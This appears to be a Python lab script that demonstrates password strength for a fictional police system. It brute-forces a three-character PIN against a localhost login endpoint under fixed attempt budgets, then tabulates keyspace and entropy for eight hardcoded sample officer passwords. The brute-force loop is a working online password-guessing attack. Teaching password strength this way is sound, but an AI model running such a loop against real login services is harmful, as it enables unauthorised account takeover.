from itertools import product
import math
import requests

LAB_URL = "http://127.0.0.1:8000"
ALPHABET = "abc123"

candidates = ["".join(c) for k in range(1, 4)
              for c in product(ALPHABET, repeat=k)]
b2a_index = candidates.index("b2a") + 1

print("\n=== Part 1: Brute-Force Alphabet & Boundary Analysis (Alphabet='abc123', MaxLen=3) ===")
print(
    f"Total Search Space (6^1 + 6^2 + 6^3): {len(candidates)} candidates per account")
print(
    f"Position of pc_smith's PIN ('b2a') in search space: Attempt #{b2a_index}")

for budget in (50, 120):
    attempts = 0
    hit = None
    for pw in candidates:
        if attempts >= budget:
            break
        res = requests.post(
            f"{LAB_URL}/login", json={"username": "pc_smith", "password": pw}, timeout=2)
        if res.status_code == 404:
            res = requests.post(
                f"{LAB_URL}/api/login", json={"username": "pc_smith", "password": pw}, timeout=2)
        attempts += 1
        if res.json().get("authenticated") is True:
            hit = pw
            break
    status = f"CRACKED ('{hit}' at attempt #{attempts})" if hit else f"FAILED (stopped at '{pw}', before #{b2a_index})"
    print(f"  Budget = {budget:3d} attempts -> {status}")

print("\n=== Part 2: Exponential Search-Space Growth Across All 8 PNLD Officers ===")
officers_pw = [
    ("pc_smith",     "b2a",                           "Cat-A: 3-char PIN",      6),
    ("det_brown",    "p0l1c3",                        "Cat-D: 6-char Leet",     36),
    ("pc_jones",     "sunshine",
     "Cat-A: 8-char Lower",    26),
    ("it_support",   "admin123",
     "Cat-A: 8-char Alphanum", 36),
    ("sgt_taylor",   "P@ssw0rd",
     "Cat-B: 8-char Complex",  95),
    ("insp_wilson",  "police2024",
     "Cat-C: 10-char Word+Yr", 36),
    ("supt_clark",   "K9#vL2!xQ8@mR5$z",              "Cat-E: 16-char Random",  95),
    ("chief_davies", "crimson-falcon-glacier-anchor", "Cat-F: 29-char Phrase",  27),
]

print(f"{'Officer':14} {'Category':24} {'Len':>4} {'Pool':>5} {'Keyspace (Pool^Len)':>22} {'Entropy':>10}")
print("-" * 86)
for user, pw, cat, pool in officers_pw:
    space = float(pool) ** len(pw)
    entropy = len(pw) * math.log2(pool)
    print(f"{user:14} {cat:24} {len(pw):>4} {pool:>5} {space:22.3e} {entropy:8.1f} b")
